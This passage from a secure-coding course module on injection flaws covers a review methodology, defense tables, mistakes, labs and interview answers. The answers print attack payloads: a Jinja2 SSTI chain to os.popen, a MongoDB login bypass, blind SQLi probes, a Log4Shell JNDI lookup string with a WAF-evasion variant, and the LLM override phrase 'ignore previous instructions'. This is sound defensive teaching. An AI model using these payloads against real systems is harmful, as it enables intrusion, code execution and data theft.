| LLM prompts | concatenated instructions + data | "ignore previous instructions" (Module 20) | no channel separation exists, so defenses go outside the model |

---

## 10. A methodology for finding injection in code review
```
1. Enumerate sinks (interpreters) in the codebase:
   grep -nE "execute\(|raw\(|text\(|subprocess|os\.system|popen|shell=True|from_string|render_template_string|
             pickle\.loads?|yaml\.load|ObjectInputStream|XMLParser|DocumentBuilderFactory|eval\(|exec\(" -r .
2. For each sink, ask: is the code argument a constant?
     yes → safe (check that data goes through the parameter channel)
     no  → trace backwards: where do the non-constant parts come from?
3. Sources: request params/body/headers/cookies, files, queues, DB rows (second-order), env from users, LLM output.
4. Sanitizers: are they correct for *this* interpreter and *this* context? (shlex.quote is for POSIX sh,
   not cmd.exe; html.escape is not SQL escaping; int() is a great sanitizer.)
5. Write the exploit or a unit test proving the flow, then fix with the channel-separation pattern.
```
Module 12's lab builds exactly this source → sink taint tracking with Python's `ast` module.

---

## Defense-in-depth summary

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Parameterized queries / prepared statements | Code | SQLi through values | Dynamic identifiers; stored procs that concatenate; second-order if any query concatenates |
| Allowlists for identifiers/enums | Code | Injection through `ORDER BY`, table names, operators | Logic bugs in what's allowed |
| Type coercion and schema validation (`String()`, `int()`, JSON Schema) | Code / framework | NoSQL operator injection, mass "filter" injection | Injection within valid strings |
| argv lists, no shell, `--` | Code | Command injection; most argument injection | Programs that interpret args as code or paths |
| Constant templates + render context | Code | SSTI | XSS if autoescape is off |
| Sandboxed template env / logic-less templates | Library | Some SSTI escalations | Sandbox escapes (historical CVEs) |
| Data-only formats (JSON, protobuf) + MAC | Design | Deserialization RCE, tampering | Polymorphic-type JSON libraries |
| `defusedxml` / `disallow-doctype-decl` | Library config | XXE, billion laughs | XSLT injection, XInclude if enabled |
| Structured (JSON) logging, output encoding in viewers | Logging | Log forging, viewer XSS | Logger-side evaluation bugs (Log4Shell needs patching) |
| Least-privilege DB/OS accounts | Infra | Blast radius: file writes, `xp_cmdshell`, reading other schemas | The data the app legitimately reads |
| seccomp/AppArmor (no `execve` for web workers) | OS | Post-exploitation of command injection, SSTI, deserialization | Data theft via the app's own permissions |
| Egress filtering | Network | OOB exfiltration (XXE, blind SQLi via DNS), reverse shells | In-band exfiltration |
| WAF / RASP | Edge / runtime | Noisy, known payloads; buys time for patching | Determined attackers (encodings, logic) |
| SAST taint analysis + code review | SDLC | New injection flows before merge | Flows across services, dynamic dispatch |

## Common mistakes engineers make
1. **Escaping instead of parameterizing**, or escaping for the wrong interpreter (HTML-escaping SQL, `shlex.quote` for Windows).
2. **`execute("... %s" % x)`** instead of `execute("... %s", (x,))`. One character, total difference.
3. **Trusting data from your own database** (second-order SQLi) or from internal services and queues.
4. **Passing request bodies directly into ORM filters** (`filter(**request.GET)`, `findOne(req.body)`).
5. **`shell=True` "because the command has a pipe"**. Build the pipeline with two `Popen` objects instead.
6. **Forgetting argument injection** after removing the shell.
7. **`render_template_string` with f-strings** for "small dynamic templates".
8. **Using pickle for caches, sessions or ML models** that cross a trust boundary (Redis, S3, user uploads, Hugging Face).
9. **Enabling `resolve_entities`/`load_dtd`** to "fix" a parsing error, or pinning `lxml<5`.
10. **Relying on a WAF** as the injection control.
11. **Verbose SQL errors in responses**, which turn blind SQLi into error-based SQLi.
12. **Running the app's DB user as owner/superuser**, which turns SQLi into file write or RCE.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [07.1 SQLi login bypass + UNION](labs/sqli-login-union/LAB.md) | Auth bypass, column counting, schema/user dump, boolean-blind binary search; patch with parameters | ★★☆☆☆ | 60–90 min |
| [07.2 Command injection in ping](labs/command-injection-ping/LAB.md) | Four shell-metacharacter payloads to `id`; patch with argv + validation + `--` | ★☆☆☆☆ | 30–45 min |
| [07.3 Jinja2 SSTI → RCE](labs/ssti-jinja2/LAB.md) | Detect, fingerprint, walk `__globals__` to `os.popen`; patch with constant template + sandbox | ★★★☆☆ | 45–75 min |
| [07.4 pickle deserialization](labs/pickle-deserialization/LAB.md) | `__reduce__` payload in a cookie; patch with JSON + HMAC | ★★☆☆☆ | 45 min |
| [07.5 XXE with lxml](labs/xxe-lxml/LAB.md) | Read `/etc/passwd` via an external entity; patch with defusedxml | ★★☆☆☆ | 45 min |

Run all of them: `make test-labs M=07`.

## Interview questions

<details><summary>1. What is the root cause shared by SQLi, command injection, SSTI and XXE?</summary>

Code/data confusion: the program builds a string in an interpreted language (SQL, sh, a template language, XML with DTDs) by concatenating trusted code with untrusted data, and the interpreter can't tell them apart because the boundary is encoded in-band (quotes, metacharacters, braces). The general fix is to send code and data through separate channels the interpreter keeps apart: bound parameters, argv arrays, render context, DTD-free parsing. When no separate channel exists, use allowlists, and as a last resort, context-exact escaping.
</details>

<details><summary>2. Explain how a parameterized query prevents SQL injection at the protocol level.</summary>

The SQL text containing placeholders is sent and compiled first. In PostgreSQL's extended protocol that is a `Parse` message; in SQLite, `sqlite3_prepare_v2` produces VDBE bytecode. The query structure is fixed at that point. Parameter values are then sent separately (a `Bind` message with length-prefixed values, or `sqlite3_bind_*` into registers) and are never fed to the SQL tokenizer. A `'` in a value is a byte in a string, not a delimiter. Caveat: some drivers *emulate* prepares by escaping and interpolating client-side (PDO's MySQL default, PyMySQL). That's usually safe if the connection charset is set correctly, but it is escaping, not separation.
</details>

<details><summary>3. You can't parameterize ORDER BY. How do you handle a user-selectable sort column?</summary>

Map user-supplied tokens to identifiers you wrote, using an allowlist dict (`{"price": "price", "-price": "price DESC"}`), and fall back to a default for unknown values. Never pass the raw value through `quote_identifier`-style escaping as your main defense. The same applies to table names, column lists and `ASC`/`DESC`. In ORMs, map to column objects rather than strings (`getattr(Model, allowed[key])`).
</details>

<details><summary>4. What is second-order SQL injection? Why does it survive "we parameterize all user input"?</summary>

The payload is stored safely (parameterized INSERT) and later read back and concatenated into another query, often in a batch job, admin report or stored procedure written by a different team. It survives because the team thought of "user input" as "request parameters" rather than "any data not constant in the code". The rule should be "every query uses parameters for every value, regardless of origin". SAST that treats DB reads as taint sources helps find it.
</details>

<details><summary>5. How does blind boolean SQLi extract data, and how many requests does it take?</summary>

You find a condition that changes the response (a result appears or not, a different status, a length difference). Then you ask yes/no questions such as `ASCII(SUBSTR((SELECT password FROM users LIMIT 1), i, 1)) > mid` and binary-search each character. For printable ASCII that is about 7 requests per character. Time-based blind does the same with a delay as the signal (`IF(cond, SLEEP(2), 0)`). It is slower and noisier, so you use statistics over repeated measurements. Out-of-band (DNS exfiltration) can move whole strings per request where the DBMS supports it.
</details>

<details><summary>6. How do NoSQL injections differ from SQL injections? Give a MongoDB example and fix.</summary>

The query is an object rather than a string, so the injection is *structural*: the attacker sends an object where a string was expected. `{"username":"admin","password":{"$ne":null}}` bypasses login, `$regex` gives blind extraction, and `$where` executes JavaScript. Query-string parsers also turn `password[$ne]=` into objects. Fix: validate types with a schema or coerce to strings, never pass `req.body` as a filter, verify passwords in code against a hash, disable server-side JS, and optionally sanitize keys starting with `$`.
</details>

<details><summary>7. Is subprocess.run(list, shell=False) always safe from injection?</summary>

It is safe from *shell* injection, because no shell parses the string. It is not safe from *argument* injection: a value starting with `-` can be read as an option by the target program (`curl -o`, `git --upload-pack`, `tar --checkpoint-action`, `ssh -oProxyCommand`). Some programs also interpret arguments as code or paths (`find -exec`, ImageMagick delegates). Mitigate with `--` (end of options), validation that values don't start with `-`, allowlists, and library calls instead of CLIs. On Windows, `CreateProcess` passes a single command line that each program re-parses, so even "argv" isn't a clean separation there.
</details>

<details><summary>8. Walk me through escalating Jinja2 SSTI to RCE.</summary>

Confirm evaluation with `{{7*7}}` and fingerprint with `{{7*'7'}}` (7777777 = Jinja2). Template expressions map to Python attribute access, so start from any reachable object and navigate to a module that has `os`. `cycler.__init__.__globals__.os.popen('id').read()` works because `cycler` is a Jinja2 global whose `__init__` is a function with the module's globals. Generically, go `''.__class__.__mro__[1].__subclasses__()` to find a class whose `__init__.__globals__['__builtins__']` gives `__import__`. In Flask you can often read `config` directly for secrets. Fix: never build template source from input; pass input in the context; autoescape; SandboxedEnvironment only as defense in depth.
</details>

<details><summary>9. Why is pickle unsafe, and is signing the pickle with HMAC an acceptable fix?</summary>

Unpickling executes a program in pickle's VM, which can import any callable (`GLOBAL`) and call it with chosen arguments (`REDUCE`), so loading attacker bytes is arbitrary code execution. An HMAC prevents attackers from creating new blobs only while the key stays secret. Leaked keys (in repos, error pages, SSRF to env vars) have repeatedly turned into RCE, as with Django's old PickleSerializer sessions. Defense in depth says don't make key secrecy the only thing standing between you and RCE: use a data-only format (JSON) *and* a MAC.
</details>

<details><summary>10. Explain a Java deserialization gadget chain to a non-Java engineer.</summary>

Java's `readObject` reconstructs objects of any serializable class on the classpath and runs their custom deserialization hooks. The attacker can't send new code, but they can choose which existing classes to instantiate and how to wire their fields together. They pick a chain where one class's hook calls a method on a field (e.g. `HashMap` calls `hashCode` on keys), that method calls another (`LazyMap.get` calls a `Transformer`), and the end of the chain uses reflection to call `Runtime.exec`. It's like ROP for objects: reusing existing code fragments ("gadgets") in an attacker-chosen order. Fixes: don't deserialize untrusted data; use JEP 290 allowlist filters; use data-only formats.
</details>

<details><summary>11. Is Python's xml.etree vulnerable to XXE?</summary>

No, not to external entity file reads. ElementTree (expat) doesn't fetch external entities and reports an undefined entity instead. Python since 3.7.1 also defaults SAX's external general entities off, and expat ≥ 2.4.1 has billion-laughs protection. The real risks in Python are lxml configured with `resolve_entities=True` (or lxml < 5 defaults), and XML handled by non-Python components. `defusedxml` remains the recommended belt-and-braces choice for untrusted XML. In Java, the JAXP factories historically *were* vulnerable by default, which is where most XXE comes from today.
</details>

<details><summary>12. What can an attacker do with XXE besides reading files?</summary>

SSRF (entity URLs pointing at internal HTTP services or cloud metadata), blind out-of-band exfiltration through parameter entities and an attacker-hosted DTD, error-based exfiltration through file-not-found messages that contain data, denial of service through entity expansion (billion laughs) or reading `/dev/random`, and in some stacks (PHP `expect://`) command execution. On Java, `jar:` URLs can drop temporary files and `netdoc:`/`gopher:` (old JDKs) enabled protocol smuggling.
</details>

<details><summary>13. How was Log4Shell an injection vulnerability?</summary>

Log4j 2 treated logged *messages* as templates and evaluated `${...}` lookups in them, including `${jndi:ldap://host/x}`, which made the JVM do a JNDI lookup and, on older JDKs, load and run a remote class. Any attacker-controlled string that got logged (User-Agent, username, chat message) became code for the logger, the classic data-to-code confusion inside a library everyone assumed was a passive sink. Fixes: upgrade to 2.17.1+, which removed message lookups and restricted JNDI. Mitigations: egress filtering (blocked the LDAP callback), WAF rules (bypassed by `${${lower:j}ndi:...}`), and SBOMs to find affected versions (Module 12).
</details>

<details><summary>14. Where would you put a WAF in your injection defense strategy?</summary>

As a detection and time-buying layer: virtual patching while a fix rolls out, blocking commodity scanners, and producing alerts. Not as the control. WAFs match syntax, and injection payloads have effectively unlimited equivalent encodings (comments, case, alternative functions, encoding layers, JSON vs form bodies). WAFs also can't see second-order flows or internal traffic. The actual control is channel separation in code, backed by SAST in CI, least privilege and egress control.
</details>

<details><summary>15. Your app runs `convert user_upload.png out.jpg` with an argv list. What can still go wrong?</summary>

The filename can start with `-` (option injection). Use `--` or prefix with `./`. The *content* can exploit ImageMagick itself: ImageTragick (CVE-2016-3714) used delegate commands in MVG/SVG files, and ImageMagick's format detection follows the content, not the extension. Ghostscript-backed formats (PS/PDF/EPS) have had many RCEs. Mitigations: restrict formats via `policy.xml`, validate magic bytes, process in a sandbox (no network, seccomp, separate container), and prefer a narrower library (e.g. libvips) for common formats.
</details>

<details><summary>16. A developer escapes SQL with `value.replace("'", "''")`. Is that safe?</summary>

For standard SQL string literals in some engines, doubling quotes is the correct escaping, but it is fragile. It fails in MySQL with `NO_BACKSLASH_ESCAPES` off (a trailing `\` escapes the closing quote: `\'` becomes `\''`), with multibyte charset tricks, in numeric contexts where no quotes are used at all (`WHERE id = 1 OR 1=1`), for identifiers, and in `LIKE` patterns. It also has to be applied at every call site forever. Use parameters.
</details>

## Further reading
- OWASP Cheat Sheets: SQL Injection Prevention, Query Parameterization, OS Command Injection Defense, Deserialization, XXE Prevention.
- SQLite C API: `sqlite3_prepare_v2`, `sqlite3_bind_*`; PostgreSQL docs, "Message Flow: Extended Query" (Frontend/Backend Protocol, chapter 55).
- Python docs: `pickle` security warning; "XML vulnerabilities" table (`xml` package docs); `subprocess` security considerations.
- James Kettle, "Server-Side Template Injection: RCE for the modern webapp", Black Hat USA 2015.
- Chris Frohoff and Gabriel Lawrence, "Marshalling Pickles", AppSecCali 2015; the `ysoserial` project.
- Alvaro Muñoz and Oleksandr Mirosh, "Friday the 13th: JSON Attacks", Black Hat USA 2017.
- Timothy Morgan, "XML Schema, DTD, and Entity Attacks", 2014; Nicolas Grégoire's XXE research.
- JEP 290: Filter Incoming Serialization Data.
- CVE-2021-44228 (Log4Shell) advisory and the Apache Log4j security page.
- PortSwigger Web Security Academy: SQLi, OS command injection, SSTI, XXE, insecure deserialization labs.
- CWE-89, CWE-78, CWE-88 (argument injection), CWE-1336 (SSTI), CWE-502, CWE-611, CWE-117.

## Ethics & legal note
Practice injection only against these labs, intentionally vulnerable apps (DVWA, Juice Shop, WebGoat), CTFs, or systems you are explicitly authorized to test. Injection payloads can **destroy data** (stacked queries, `DROP`, shell commands) and can expose other people's personal data. On an authorized engagement, use read-only proofs (`SELECT @@version`, `id`), stop at proof of impact, don't dump real user data, and report immediately. Automated tools like sqlmap can generate heavy load and destructive queries at high risk levels, so read the rules of engagement first. Unauthorized testing is a crime under laws like the CFAA and the Computer Misuse Act.
